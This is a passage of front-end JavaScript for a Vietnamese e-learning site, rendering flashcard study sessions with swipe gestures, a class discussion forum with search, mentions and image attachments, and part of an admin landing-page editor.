      <label class="field">Phạm vi<select data-chg="fs" data-d="${key}" data-k="mod"><option value="0">Cả ${NM.length} module</option>${NM.map(m => `<option value="${m}" ${f.mod === String(m) ? 'selected' : ''}>M${m}. ${esc(fcModName(m))}</option>`).join('')}</select></label>
      <label class="field">Số thẻ<select data-chg="fs" data-d="${key}" data-k="n">${['10', '20', '30', '50'].map(n => `<option ${f.n === n ? 'selected' : ''}>${n}</option>`).join('')}</select></label></div>
     <div class="field">Chọn thẻ<div class="seg" role="group">${[['new', 'Chưa nhớ'], ['review', 'Cần xem lại'], ['all', 'Tất cả']].map(o => `<button data-act="fsonly" data-d="${key}" data-v="${o[0]}" aria-pressed="${f.only === o[0]}">${o[1]}</button>`).join('')}</div></div>
     <div><button class="btn" data-act="fstart" data-d="${key}">${ic('arrow')}Vào học</button></div></section>`; };
  const C = D.fstate.cards, per = NM.map(m => { const ids = DECK.filter(c => c.m === m); return { m, name: fcModName(m), n: ids.length, known: ids.filter(c => C[c.id] === 1).length, review: ids.filter(c => C[c.id] === 0).length }; });
  return `<div class="page">
   <div class="page-head"><div><h1>Flashcard</h1><p class="sub">Đọc thẻ, chạm để lật, rồi quẹt: <strong>phải là đã nhớ</strong>, <strong>trái là xem lại sau</strong>. Thẻ "xem lại" sẽ quay lại vài lượt sau trong cùng phiên. Tiến độ được lưu cho lần sau.</p></div></div>
   <div class="grid g2">
    ${deck('k', 'Thẻ kiến thức', 'cards', cc ? `${DECK.length} thẻ thuật ngữ và khái niệm theo ${NM.length} module.` : `${DECK.length} thẻ thuật ngữ và khái niệm, ${perMod} thẻ mỗi module.`)}
    ${cc ? `<section class="card stack fc-deck"><div class="row" style="gap:12px"><span class="entry-ic">${ic('exam')}</span><div class="grow"><h2>Câu hỏi trắc nghiệm</h2><p class="small muted">${D.fstate.totals.q} câu trắc nghiệm của khóa nằm ở mục Thi thử.</p></div></div>
      <ul class="small fc-go"><li><strong>Luyện:</strong> chọn đáp án là thấy đúng sai và giải thích ngay, không tính giờ.</li><li><strong>Thi:</strong> có đồng hồ đếm ngược, chấm điểm khi nộp, đề như thi thật.</li><li>Làm theo từng module, kể cả chủ đề AI (M21), hoặc cả khóa.</li></ul>
      <div><a class="btn" href="#/thi-thu">${ic('arrow')}Mở Thi thử</a></div></section>` : deck('q', 'Thẻ quiz', 'exam', `Rút ngẫu nhiên từ kho ${D.fstate.totals.q} câu hỏi. Mặt sau là đáp án và giải thích.`)}
   </div>
   <section class="card"><div class="card-h"><div><h2>Thẻ kiến thức theo module</h2><p class="small muted">Bấm một module để học riêng phần đó.</p></div></div>
    <div class="mods">${per.map(x => `<button class="mod fc-modrow" data-act="fmod" data-m="${x.m}"><span class="lbl"><b>M${x.m}</b>${esc(x.name)}</span>${bar(x.n ? x.known / x.n * 100 : 0, 'ok')}<span class="val small">${x.known}/${x.n}${x.review ? ` <span class="xs" style="color:var(--warn)">· ${x.review} xem lại</span>` : ''}</span></button>`).join('')}</div></section>
  </div>`;
}
function fcFace(c, back) {
  const mod = `<span class="pill acc">M${c.m}. ${esc(fcModName(c.m))}</span>`;
  if (c.kind === 'k') return back
    ? `<div class="fc-face fc-back">${mod}<p class="fc-term-sm">${esc(c.f)}</p><p class="fc-body">${esc(c.b)}</p></div>`
    : `<div class="fc-face fc-front">${mod}<p class="fc-term">${esc(c.f)}</p><p class="fc-hint">Chạm hoặc nhấn Space để lật</p></div>`;
  return back
    ? `<div class="fc-face fc-back">${mod}<p class="fc-q-sm">${esc(c.q)}</p><p class="fc-ans">${ic('check')}<span><b>${L4[c.a]}.</b> ${esc(c.o[c.a])}</span></p><p class="fc-body">${esc(c.e)}</p></div>`
    : `<div class="fc-face fc-front">${mod}<p class="fc-q">${esc(c.q)}</p><ol class="fc-opts">${c.o.map((o, k) => `<li><b>${L4[k]}</b>${esc(o)}</li>`).join('')}</ol><p class="fc-hint">Nghĩ ra đáp án, rồi chạm để lật</p></div>`;
}
function vFlashPlay() {
  const c = FL.queue[FL.i], nx = FL.queue[FL.i + 1], done = FL.i, total = FL.queue.length;
  return `<div class="page fc-page"><div class="fc-top">
    <button class="btn ghost sm" data-act="fexit">${ic('x')}Thoát</button>
    <div class="grow stack tight" style="max-width:420px"><div class="row between small"><span>${FL.deck === 'k' ? 'Thẻ kiến thức' : 'Thẻ quiz'}</span><span class="num">Thẻ ${Math.min(done + 1, total)}/${total}</span></div>${bar(done / total * 100, '')}</div>
    <div class="row" style="gap:8px"><span class="pill warn num">${ic('refresh')}${FL.review.size}</span><span class="pill ok num">${ic('check')}${FL.known.size}</span></div></div>
   <div class="fc-stage">
    ${nx ? `<div class="fc-card under" aria-hidden="true"><div class="fc-inner">${fcFace(nx, false)}</div></div>` : ''}
    <div class="fc-card top ${FL.flipped ? 'flipped' : ''}" id="fc-top" tabindex="0" aria-label="Thẻ ${done + 1}. Nhấn Space để lật, mũi tên phải là đã nhớ, trái là xem lại sau">
     <div class="fc-inner">${fcFace(c, false)}${fcFace(c, true)}</div>
     <span class="fc-stamp l">Xem lại</span><span class="fc-stamp r">Đã nhớ</span>
    </div>
   </div>
   <div class="fc-actions">
    <button class="fc-btn warn" data-act="fswipe" data-v="-1">${ic('refresh')}<span>Xem lại sau</span><kbd>←</kbd></button>
    <button class="fc-btn" data-act="fflip">${ic('cards')}<span>Lật thẻ</span><kbd>Space</kbd></button>
    <button class="fc-btn ok" data-act="fswipe" data-v="1">${ic('check')}<span>Đã nhớ</span><kbd>→</kbd></button>
   </div></div>`;
}
function vFlashDone() {
  const k = FL.known.size, r = FL.review.size, revCards = FL.base.filter(c => FL.review.has(c.id));
  return `<div class="page fc-page"><section class="card stack" style="max-width:640px;margin:24px auto;width:100%">
    <p class="xs muted" style="text-transform:uppercase;letter-spacing:.08em;font-weight:600">Xong phiên ${FL.deck === 'k' ? 'thẻ kiến thức' : 'thẻ quiz'}</p>
    <div class="row" style="gap:28px"><div><span class="hero-num" style="color:var(--ok)">${k}</span><p class="small muted">thẻ đã nhớ</p></div><div><span class="hero-num" style="color:var(--warn)">${r}</span><p class="small muted">thẻ cần xem lại</p></div></div>
    ${revCards.length ? `<div class="stack tight"><h3>Cần xem lại</h3><div class="list">${revCards.slice(0, 8).map(c => `<div><span class="feed-ic" style="color:var(--warn)">${ic('refresh')}</span><div class="grow small">${esc(c.kind === 'k' ? c.f : c.q)}</div><span class="pill">M${c.m}</span></div>`).join('')}</div>${revCards.length > 8 ? `<p class="xs muted">và ${revCards.length - 8} thẻ khác</p>` : ''}</div>` : '<p class="note ok">Bạn nhớ hết mọi thẻ trong phiên này.</p>'}
    <div class="row">${r ? `<button class="btn" data-act="fagain">${ic('refresh')}Ôn lại ${r} thẻ cần xem lại</button>` : ''}<button class="btn ${r ? 'ghost' : ''}" data-act="fnew">${ic('cards')}Bộ thẻ mới</button><button class="btn ghost" data-act="fhome">Về trang Flashcard</button></div>
  </section></div>`;
}
function flashBegin(deck, cards) {
  if (!cards.length) { toast('Không còn thẻ nào khớp lựa chọn này. Thử chọn "Tất cả".'); return; }
  FL = { phase: 'play', course: fcCourse(), deck, base: cards, queue: cards.slice(), i: 0, flipped: false, known: new Set(), review: new Set(), requeue: {} };
  render(); window.scrollTo(0, 0); const t = $('#fc-top'); if (t) t.focus();
}
async function flashStart(deck) {
  const f = FS[deck], n = Number(f.n), mod = Number(f.mod);
  if (deck === 'k') {
    const C = D.fstate ? D.fstate.cards : {};
    let pool = fcDeck().filter(c => !mod || c.m === mod);
    if (f.only === 'new') pool = pool.filter(c => C[c.id] !== 1); else if (f.only === 'review') pool = pool.filter(c => C[c.id] === 0);
    flashBegin('k', shuffleArr(pool).slice(0, n).map(c => Object.assign({ kind: 'k' }, c)));
  } else {
    try { const d = await api(`flash/quiz?n=${n}&mod=${mod}&only=${f.only}${fcQ()}`); flashBegin('q', d.cards.map(c => Object.assign({ kind: 'q' }, c))); } catch (e) { toast(e.message); }
  }
}
const shuffleArr = a => { a = a.slice(); for (let i = a.length - 1; i > 0; i--) { const j = Math.floor(Math.random() * (i + 1)); [a[i], a[j]] = [a[j], a[i]]; } return a; };
function flashEnd() {
  if (FL.known.size + FL.review.size) api('flash/session', { course: FL.course || undefined, deck: FL.deck === 'k' ? 'knowledge' : 'quiz', known: FL.known.size, review: FL.review.size }).then(refreshOv).catch(() => {});
}
function flashFlip() { const t = $('#fc-top'); if (!t) return; FL.flipped = !FL.flipped; t.classList.toggle('flipped', FL.flipped); }
function flashFly(dir) {
  const t = $('#fc-top'); if (!t || FL.busy) return; FL.busy = true;
  t.classList.add('fly'); t.style.transform = `translateX(${dir * 130}vw) rotate(${dir * 24}deg)`; t.style.opacity = '0';
  setTimeout(() => flashSwipe(dir), 230);
}
function flashSwipe(dir) {
  FL.busy = false; const c = FL.queue[FL.i], known = dir > 0;
  if (known) { FL.known.add(c.id); FL.review.delete(c.id); } else { FL.review.add(c.id); FL.known.delete(c.id); }
  if (D.fstate) D.fstate.cards[c.id] = known ? 1 : 0;
  api('flash/mark', { course: FL.course || undefined, id: c.id, known }).catch(e => toast(e.message));
  if (!known && (FL.requeue[c.id] || 0) < 2) { FL.requeue[c.id] = (FL.requeue[c.id] || 0) + 1; FL.queue.splice(Math.min(FL.queue.length, FL.i + 5), 0, c); }
  FL.i++; FL.flipped = false;
  if (FL.i >= FL.queue.length) { FL.phase = 'done'; flashEnd(); }
  render(); const t = $('#fc-top'); if (t) t.focus();
}
// Kéo thẻ bằng chuột hoặc ngón tay: kéo quá 110px thì tính là quẹt, chạm nhẹ thì lật.
document.addEventListener('pointerdown', e => {
  const t = e.target.closest && e.target.closest('#fc-top'); if (!t || FL.busy || e.button > 0) return;
  FDRAG = { el: t, x0: e.clientX, y0: e.clientY, dx: 0, id: e.pointerId }; t.setPointerCapture(e.pointerId); t.classList.add('drag');
});
document.addEventListener('pointermove', e => {
  if (!FDRAG || e.pointerId !== FDRAG.id) return; const dx = e.clientX - FDRAG.x0; FDRAG.dx = dx;
  FDRAG.el.style.transform = `translateX(${dx}px) rotate(${dx / 18}deg)`;
  FDRAG.el.style.setProperty('--swl', Math.min(1, Math.max(0, -dx / 110))); FDRAG.el.style.setProperty('--swr', Math.min(1, Math.max(0, dx / 110)));
});
const endDrag = e => {
  if (!FDRAG || e.pointerId !== FDRAG.id) return; const { el, dx } = FDRAG; FDRAG = null; el.classList.remove('drag');
  if (Math.abs(dx) > 110) return flashFly(dx > 0 ? 1 : -1);
  el.style.transform = ''; el.style.setProperty('--swl', 0); el.style.setProperty('--swr', 0);
  if (Math.abs(dx) < 6 && e.type === 'pointerup') flashFlip();
};
document.addEventListener('pointerup', endDrag); document.addEventListener('pointercancel', endDrag);

/* ---------- thảo luận: chủ đề + bình luận, tìm kiếm không phân biệt dấu ---------- */
const FO = { q: '', list: null, listKey: '', loading: '', th: null, tid: '', compose: false, dT: '', dB: '', dC: '', dR: '', imgs: [], rImgs: [], reply: null, edit: '', dE: '', dE2: '', focus: '', jump: '', people: null, peopleFor: '' };
const foFold = s => String(s || '').normalize('NFD').replace(/[̀-ͯ]/g, '').replace(/[đĐ]/g, 'd').toLowerCase();
function foHl(text, q) { // escape + tô sáng từ khóa (so khớp không dấu)
  const t = String(text || ''), terms = foFold(q).split(/\s+/).filter(Boolean), f = foFold(t);
  if (!terms.length || f.length !== t.length) return esc(t);
  const m = new Array(t.length).fill(false);
  for (const w of terms) for (let i = f.indexOf(w); i >= 0; i = f.indexOf(w, i + 1)) if (!i || !/[a-z0-9]/.test(f[i - 1])) for (let k = i; k < i + w.length; k++) m[k] = true;
  let out = '', on = false; for (let i = 0; i < t.length; i++) { if (m[i] !== on) { out += m[i] ? '<mark>' : '</mark>'; on = m[i]; } out += esc(t[i]); }
  return out + (on ? '</mark>' : '');
}
const foMen = (text, q, men) => String(text || '').split(/(@[a-z0-9._-]{3,32})/gi).map((p, i) => { if (!(i % 2)) return foHl(p, q); const k = p.slice(1).toLowerCase().replace(/[._-]+$/, ''); if (k === 'all' || k === 'everyone') return `<span class="mention mention-all" title="Thông báo cả lớp">@cả lớp</span>${esc(p.slice(1 + k.length))}`; const n = men && men[k]; return n ? `<span class="mention" title="@${esc(k)}">@${foHl(n, q)}</span>${esc(p.slice(1 + k.length))}` : foHl(p, q); }).join('');
const foRich = (text, q, men) => String(text || '').split(/(https?:\/\/[^\s<>"']+)/g).map((p, i) => i % 2 ? `<a href="${esc(p)}" target="_blank" rel="noopener noreferrer">${esc(p)}</a>` : foMen(p, q, men)).join('');
function foPeopleLoad(cid) { if (FO.peopleFor === cid) return; FO.peopleFor = cid; api('thread/people?course=' + encodeURIComponent(cid)).then(r => { FO.people = r.items; }).catch(() => { FO.peopleFor = ''; }); }
/* gợi ý @nhắc tên: gõ @ trong ô soạn thảo -> danh sách người trong khóa */
const MN = { el: null, ta: null, items: [], i: 0, at: 0 };
function mnClose() { if (MN.el) MN.el.remove(); MN.el = null; MN.ta = null; }
function mnCheck(ta) {
  const pos = ta.selectionStart, before = ta.value.slice(0, pos), m = before.match(/(^|\s)@([^\s@]{0,30})$/);
  if (!m || !FO.people) return mnClose();
  const w = foFold(m[2]); MN.at = pos - m[2].length - 1;
  MN.items = FO.people.filter(x => !w || foFold(x.name).split(/\s+/).some(t => t.startsWith(w)) || foFold(x.name).startsWith(w) || x.username.startsWith(w)).slice(0, 7);
  // Giảng viên: gợi ý @all để báo cả lớp (đặt lên đầu)
  if (ME && ME.role === 'admin' && (!w || 'all'.startsWith(w) || 'everyone'.startsWith(w) || 'calop'.startsWith(w))) MN.items.unshift({ username: 'all', name: 'Tất cả lớp', role: 'all' });
  if (!MN.items.length) return mnClose();
  MN.ta = ta; MN.i = 0; if (!MN.el) { MN.el = document.createElement('div'); MN.el.className = 'mn-pop'; MN.el.setAttribute('role', 'listbox'); document.body.appendChild(MN.el);
    MN.el.addEventListener('mousedown', e => { const b = e.target.closest('[data-i]'); if (b) { e.preventDefault(); mnPick(+b.dataset.i); } }); }
  const r = ta.getBoundingClientRect(); MN.el.style.left = (r.left + window.scrollX) + 'px'; MN.el.style.top = (r.bottom + window.scrollY + 4) + 'px'; mnDraw();
}
function mnDraw() { MN.el.innerHTML = MN.items.map((x, i) => `<div class="mn-it${i === MN.i ? ' on' : ''}${x.role === 'all' ? ' mn-all' : ''}" data-i="${i}" role="option"><span class="avatar">${x.role === 'all' ? '📢' : esc(initials(x.name))}</span><span><strong>${esc(x.name)}</strong> <span class="xs muted">@${esc(x.username)}${x.role === 'all' ? ' · báo toàn bộ học viên' : x.role === 'admin' ? ' · Giảng viên' : ''}</span></span></div>`).join(''); }
function mnPick(i) {
  const x = MN.items[i], ta = MN.ta; if (!x || !ta) return mnClose();
  const end = ta.selectionStart, ins = '@' + x.username + ' ';
  ta.value = ta.value.slice(0, MN.at) + ins + ta.value.slice(end); const c = MN.at + ins.length; ta.setSelectionRange(c, c); ta.focus();
  mnClose(); ta.dispatchEvent(new Event('input', { bubbles: true }));
}
document.addEventListener('keydown', e => {
  if (!MN.el || e.target !== MN.ta) return;
  if (e.key === 'ArrowDown' || e.key === 'ArrowUp') { e.preventDefault(); MN.i = (MN.i + (e.key === 'ArrowDown' ? 1 : MN.items.length - 1)) % MN.items.length; mnDraw(); }
  else if (e.key === 'Enter' || e.key === 'Tab') { e.preventDefault(); e.stopImmediatePropagation(); mnPick(MN.i); }
  else if (e.key === 'Escape') { e.preventDefault(); e.stopImmediatePropagation(); mnClose(); }
}, true);
document.addEventListener('click', e => { if (MN.el && !MN.el.contains(e.target) && e.target !== MN.ta) mnClose(); });
function foLoad() {
  const c = curCourse(); if (!c) return; const key = c.id + '|' + FO.q;
  if ((FO.listKey === key && FO.list) || FO.loading === key) return; FO.loading = key;
  api('threads?course=' + encodeURIComponent(c.id) + '&q=' + encodeURIComponent(FO.q)).then(r => { if (FO.loading === key) { FO.list = r; FO.listKey = key; } })
    .catch(e => toast(e.message)).finally(() => { if (FO.loading === key) { FO.loading = ''; if (route === 'thao-luan' && !arg) render(); } });
}
async function foUpload(files, isReply) {
  const arr = isReply ? FO.rImgs : FO.imgs, ta = document.getElementById(isReply ? 'fo-r' : 'fo-c');
  if (ta) { if (isReply) FO.dR = ta.value; else FO.dC = ta.value; } // giữ lại chữ đang gõ trước khi render
  let n = 0;
  for (const f of [...files]) {
    if (!f || !/^image\/(png|jpe?g|gif|webp)$/.test(f.type)) { toast('Chỉ nhận ảnh PNG, JPG, GIF, WebP.'); continue; }
    if (f.size > 5 * 1048576) { toast('Ảnh lớn hơn 5 MB bị bỏ qua.'); continue; }
    if (arr.length >= 6) { toast('Mỗi bình luận tối đa 6 ảnh.'); break; }
    const ext = f.type.split('/')[1];
    try {
      const r = await fetch('api/thread/img?' + new URLSearchParams({ ext }), { method: 'POST', headers: { 'Content-Type': f.type }, body: f, credentials: 'same-origin' });
      const d = await r.json().catch(() => ({})); if (!r.ok) throw new Error(d.error || 'Tải ảnh thất bại.');
      arr.push(d.ref); n++;
    } catch (err) { toast(err.message); }
  }
  FO.focus = isReply ? 'fo-r' : 'fo-c'; render(); if (n) toast(n + ' ảnh đã đính kèm');
}
function foOpen(id) { if (FO.tid !== id) { FO.reply = null; FO.dR = ''; FO.imgs = []; FO.rImgs = []; } FO.tid = id; FO.th = null; api('thread?id=' + encodeURIComponent(id)).then(r => { if (FO.tid === id) FO.th = r; }).catch(e => { if (FO.tid === id) FO.th = { err: e.message }; }).finally(() => { if (route === 'thao-luan' && arg === id) render(); }); }
let foT = null;
function foSearch(v) { FO.q = v; clearTimeout(foT); foT = setTimeout(() => foLoad(), 250); }
function foAfter() {
  mnClose();
  if (FO.focus) { const f = document.getElementById(FO.focus); if (f) { f.focus(); f.selectionStart = f.selectionEnd = f.value.length; } FO.focus = ''; }
  const id = query.get('c') || FO.jump; if (id && FO.th && !FO.th.err) { const t = document.getElementById('p-' + id); if (t) { t.classList.add('hl'); t.scrollIntoView({ block: 'center' }); query.delete('c'); FO.jump = ''; } }
}
function vForum() {
  const c = curCourse();
  if (!c) return `<div class="page"><div class="page-head"><h1>Thảo luận</h1></div><section class="card empty">Bạn chưa tham gia khóa học nào. <a href="#/khoa-cua-toi">Tham gia khóa học</a> để vào thảo luận.</section></div>`;
  foPeopleLoad(c.id);
  return arg ? vThread(c) : vForumList(c);
}
function vForumList(c) {
  foLoad();
  const L = FO.list && FO.listKey.split('|')[0] === c.id ? FO.list : (FO.list && FO.loading.split('|')[0] === c.id ? FO.list : null), q = FO.q.trim();
  const row = x => `<a class="fo-row" href="#/thao-luan/${x.id}"><span class="avatar">${esc(initials(x.name))}</span><span class="grow">
     <span class="fo-title">${x.pinned ? `<span class="pill acc">${ic('pin')}Ghim</span>` : ''}${x.locked ? `<span class="pill">${ic('lock')}Đã khóa</span>` : ''}<span>${foHl(x.title, q)}</span></span>
     <span class="fo-ex">${x.snip ? (x.where ? `<span class="muted">Khớp trong ${esc(x.where)}: </span>` : '') + foHl(x.snip, q) : foHl(x.excerpt, q)}</span>
     <span class="xs muted">${esc(x.name)}${x.role === 'admin' && !/giảng viên/i.test(x.name) ? ' · Giảng viên' : ''}${x.cls ? ` <span class="pill fo-cls">${esc(x.cls)}</span>` : ''} · ${ago(x.t)}${x.count ? ` · Mới nhất ${ago(x.last)} bởi ${esc(x.lastName)}` : ''}</span></span>
     <span class="fo-stats"><span class="fo-n" title="Lượt xem">${ic('eye')}${x.views}</span><span class="fo-n${x.liked ? ' liked' : ''}" title="Lượt thả tim">${ic('heart')}${x.likes}</span><span class="fo-n" title="Số bình luận">${ic('msg')}${x.count}</span></span></a>`;
  const compose = FO.compose ? `<form class="card stack" data-form="fonew"><h2>Chủ đề mới</h2>
     <label class="field" for="fo-t">Tiêu đề<input type="text" id="fo-t" maxlength="150" value="${esc(FO.dT)}" placeholder="Ví dụ: Phân biệt SYN flood và Slowloris thế nào?"></label>
     <label class="field" for="fo-b">Nội dung<textarea id="fo-b" class="fo-mn" rows="6" maxlength="5000" placeholder="Mô tả câu hỏi hoặc điều bạn muốn chia sẻ. Gõ @ để nhắc tên ai đó; có thể dán đường link.">${esc(FO.dB)}</textarea></label>
     <div class="row"><button class="btn">${ic('plus')}Đăng chủ đề</button><button type="button" class="btn ghost" data-act="fonew">Hủy</button><span class="xs muted">Mọi người trong khóa ${esc(c.name)} đều thấy chủ đề này.</span></div></form>` : '';
  const empty = !L ? '<p class="empty">Đang tải…</p>' : q ? `<p class="empty">Không tìm thấy chủ đề nào khớp “${esc(q)}”. Thử từ khóa khác, không cần gõ dấu.</p>` : `<p class="empty">Chưa có chủ đề nào. Hãy mở chủ đề đầu tiên để hỏi hoặc chia sẻ.</p>`;
  return `<div class="page"><div class="page-head"><div><h1>Thảo luận</h1><p class="sub">${ME.role === 'admin' ? `Hỏi đáp trong khóa ${esc(c.name)}. Học viên chỉ thấy chủ đề của lớp mình và của giảng viên.` : `Hỏi đáp trong ${esc((curClass() || {}).name || 'lớp')}: chỉ bạn cùng lớp và giảng viên thấy.`} Mỗi chủ đề có phần bình luận bên dưới; tìm lại bằng ô tìm kiếm (không cần gõ dấu).</p></div>
     ${FO.compose ? '' : `<button class="btn" data-act="fonew">${ic('plus')}Tạo chủ đề</button>`}</div>
   ${compose}
   <section class="card"><div class="fo-search">${ic('search')}<input type="search" id="fo-q" value="${esc(FO.q)}" placeholder="Tìm theo tiêu đề, nội dung, bình luận hoặc tên người viết…" aria-label="Tìm kiếm thảo luận" autocomplete="off"></div>
    <p class="xs muted" style="margin:8px 0 2px">${L ? (q ? `${L.items.length} chủ đề khớp “${esc(q)}”` : `${L.total} chủ đề`) : ''}</p>
    <div class="fo-list">${L && L.items.length ? L.items.map(row).join('') : empty}</div></section></div>`;
}
function vThread(c) {
  if (FO.tid !== arg) foOpen(arg);
  const back = `<a href="#/thao-luan" class="small">← Tất cả chủ đề${FO.q ? ` (đang tìm “${esc(FO.q)}”)` : ''}</a>`;
  if (!FO.th) return `<div class="page">${back}<section class="card empty">Đang tải chủ đề…</section></div>`;
  if (FO.th.err) return `<div class="page">${back}<section class="card empty">${esc(FO.th.err)}</section></div>`;
  const t = FO.th.thread, ps = FO.th.posts, q = FO.q.trim(), adm = ME.role === 'admin';
  const delBtn = (kind, id) => `<button class="btn ghost sm" data-act="${kind === 'th' ? 'fodel' : 'fopdel'}" data-id="${id}">${delArmed === kind + id ? 'Bấm lần nữa để xóa' : 'Xóa'}</button>`;
  const foShow = imgs => imgs && imgs.length ? `<div class="fo-imgs">${imgs.map(r => `<a href="api/fo-img?r=${encodeURIComponent(r)}" target="_blank" rel="noopener noreferrer"><img class="fo-img" src="api/fo-img?r=${encodeURIComponent(r)}" alt="ảnh đính kèm" loading="lazy"></a>`).join('')}</div>` : '';
  const foAtt = (arr, isReply) => `<div class="fo-att"><label class="btn ghost sm fo-att-add">${ic('image')}Ảnh<input type="file" id="${isReply ? 'fo-img-r' : 'fo-img-c'}" accept="image/png,image/jpeg,image/gif,image/webp" multiple hidden></label>${arr.length ? `<div class="fo-ups">${arr.map((r, i) => `<span class="fo-up"><img src="api/fo-img?r=${encodeURIComponent(r)}" alt=""><button type="button" class="fo-up-x" data-act="foimgx" data-i="${i}"${isReply ? ' data-r="1"' : ''} aria-label="Bỏ ảnh">${ic('x')}</button></span>`).join('')}</div>` : ''}</div>`;
  const heart = (o, attr) => `<button class="fo-like${o.liked ? ' on' : ''}" data-act="folike" ${attr} aria-pressed="${o.liked}" title="${o.liked ? 'Bỏ tim' : 'Thả tim'}">${ic('heart')}${o.likes || ''}</button>`;
  const canPost = !t.locked || adm;
  const rform = p => `<form class="cmt-form fo-rf" data-form="fopost" data-reply="${p.id}"><div class="xs muted">Trả lời <strong>${esc(p.name)}</strong> · <button type="button" class="linkbtn" data-act="foreply" data-id="">Hủy</button></div>
       <textarea id="fo-r" class="fo-mn" rows="2" maxlength="3000" placeholder="Viết câu trả lời… (gõ @ để nhắc tên, dán ảnh trực tiếp được)" aria-label="Viết câu trả lời">${esc(FO.dR)}</textarea>
       ${foAtt(FO.rImgs, true)}
       <div class="row" style="justify-content:flex-end"><button class="btn sm">${ic('reply')}Gửi trả lời</button></div></form>`;
  const post = p => `<div class="cmt" id="p-${p.id}"><span class="avatar">${esc(initials(p.name))}</span><div class="grow">
     <div class="cmt-h"><strong>${esc(p.name)}</strong>${p.role === 'admin' ? '<span class="pill acc">Giảng viên</span>' : p.cls ? `<span class="pill">${esc(p.cls)}</span>` : ''}<span class="xs muted" title="${esc(dt(p.t))}">${ago(p.t)}${p.ed ? ' · đã sửa' : ''}</span></div>
     ${FO.edit === 'p' + p.id
       ? `<form class="cmt-form" data-form="foedit" data-kind="p" data-id="${p.id}"><textarea id="fo-ep" class="fo-mn" rows="3" maxlength="3000" aria-label="Sửa bình luận">${esc(FO.dE)}</textarea>
          <div class="row" style="justify-content:flex-end"><button class="btn sm">${ic('check')}Lưu</button><button type="button" class="btn ghost sm" data-act="foeditx">Hủy</button></div></form>`
       : `${p.text ? `<p class="cmt-t">${foRich(p.text, q, p.mentions)}</p>` : ''}${foShow(p.imgs)}
     <div class="cmt-a">${heart(p, `data-post="${p.id}"`)}${canPost ? `<button data-act="foreply" data-id="${p.id}">${ic('reply')}Trả lời</button>` : ''}${p.mine || adm ? `<button data-act="foedit" data-kind="p" data-id="${p.id}">Sửa</button>` : ''}${p.mine || adm ? `<button data-act="fopdel" data-id="${p.id}">${delArmed === 'p' + p.id ? 'Bấm lần nữa để xóa' : 'Xóa'}</button>` : ''}</div>`}</div></div>`;
  const tops = ps.filter(p => !p.parent || !ps.some(x => x.id === p.parent));
  const group = p => { const rs = ps.filter(x => x.parent === p.id), open = FO.reply && (FO.reply.id === p.id || rs.some(x => x.id === FO.reply.id));
    return post(p) + (rs.length || open ? `<div class="fo-replies">${rs.map(post).join('')}${open ? rform(FO.reply) : ''}</div>` : ''); };
  const form = !canPost ? `<p class="muted small">${ic('lock')} Chủ đề đã được giảng viên khóa, không nhận thêm bình luận.</p>`
    : `<form class="cmt-form" data-form="fopost"><textarea id="fo-c" class="fo-mn" rows="3" maxlength="3000" placeholder="Viết bình luận… (gõ @ để nhắc tên, dán hoặc chọn ảnh để đính kèm)" aria-label="Viết bình luận">${esc(FO.dC)}</textarea>
       ${foAtt(FO.imgs, false)}
       <div class="row between"><span class="xs muted">Người được @nhắc tên, người mở chủ đề và những người đã bình luận sẽ nhận được thông báo.${ME.role === 'admin' ? ' Gõ @all để báo cả lớp.' : ''}</span><button class="btn sm">${ic('msg')}Gửi bình luận</button></div></form>`;
  return `<div class="page">${back}
   ${FO.edit === 'th' + t.id
     ? `<form class="card stack" data-form="foedit" data-kind="th" data-id="${t.id}"><h2>Sửa chủ đề</h2>
        <label class="field" for="fo-et">Tiêu đề<input type="text" id="fo-et" maxlength="150" value="${esc(FO.dE)}"></label>
        <label class="field" for="fo-eb">Nội dung<textarea id="fo-eb" class="fo-mn" rows="6" maxlength="5000">${esc(FO.dE2)}</textarea></label>
        <div class="row"><button class="btn">${ic('check')}Lưu</button><button type="button" class="btn ghost" data-act="foeditx">Hủy</button></div></form>`
     : `<section class="card stack"><div class="fo-th-h"><h1>${t.pinned ? `<span class="pill acc">${ic('pin')}Ghim</span> ` : ''}${t.locked ? `<span class="pill">${ic('lock')}Đã khóa</span> ` : ''}${foHl(t.title, q)}</h1>
     <div class="row">${adm ? `<button class="btn ghost sm" data-act="fomod" data-id="${t.id}" data-k="pinned" data-v="${t.pinned ? 0 : 1}">${ic('pin')}${t.pinned ? 'Bỏ ghim' : 'Ghim'}</button><button class="btn ghost sm" data-act="fomod" data-id="${t.id}" data-k="locked" data-v="${t.locked ? 0 : 1}">${ic('lock')}${t.locked ? 'Mở khóa' : 'Khóa'}</button>` : ''}${t.mine || adm ? `<button class="btn ghost sm" data-act="foedit" data-kind="th" data-id="${t.id}">Sửa</button>` : ''}${t.mine || adm ? delBtn('th', t.id) : ''}<button class="btn ghost sm" data-act="foref" aria-label="Tải lại">${ic('refresh')}</button></div></div>
    <div class="cmt-h"><span class="avatar">${esc(initials(t.name))}</span><strong>${esc(t.name)}</strong>${t.role === 'admin' ? '<span class="pill acc">Giảng viên</span>' : t.cls ? `<span class="pill">${esc(t.cls)}</span>` : ''}<span class="xs muted" title="${esc(dt(t.t))}">${ago(t.t)}${t.ed ? ' · đã sửa' : ''}</span></div>
    <p class="fo-body">${foRich(t.body, q, t.mentions)}</p>
    <div class="fo-bar">${heart(t, `data-id="${t.id}"`)}<span class="fo-n" title="Lượt xem">${ic('eye')}${t.views} lượt xem</span><span class="fo-n">${ic('msg')}${ps.length} bình luận</span></div></section>`}
   <section class="card"><div class="card-h"><h2>Bình luận <span class="muted num" style="font-weight:400">${ps.length}</span></h2></div>
    <div class="cmt-list" style="margin:0 0 12px">${tops.map(group).join('') || '<p class="muted small">Chưa có bình luận nào.</p>'}</div>${form}</section></div>`;
}
/* ---------- Admin: trình chỉnh trang chủ công khai (vLanding) ---------- */
const HE = { L: null, icons: [], imgs: [], busy: false };
function heLoad() { if (HE.L) return true; if (!HE.busy) { HE.busy = true; api('admin/home').then(r => { HE.L = (r.home && r.home.landing) ? r.home.landing : landingDefault(); HE.icons = r.icons || []; HE.imgs = r.images || []; HE.busy = false; render(); }).catch(e => { HE.busy = false; toast(e.message); }); } return false; }
function heSet(path, val) { const p = path.split('.'); let o = HE.L; for (let i = 0; i < p.length - 1; i++) { o = o[p[i]]; if (o == null) return; } const k = p[p.length - 1]; o[k] = k === 'tags' ? val.split(',').map(s => s.trim()).filter(Boolean) : val; }
